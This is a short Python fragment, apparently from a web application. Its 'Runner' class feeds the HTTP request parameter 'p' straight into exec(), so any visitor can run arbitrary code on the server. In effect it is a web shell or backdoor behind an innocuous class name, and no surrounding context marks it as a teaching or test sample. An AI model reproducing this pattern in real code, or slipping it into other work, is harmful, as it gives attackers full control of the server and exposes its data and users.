class Runner:
    def __init__(self, raw):
        self.src = raw
    def go(self):
        exec(self.src)
Runner(request.args['p']).go()
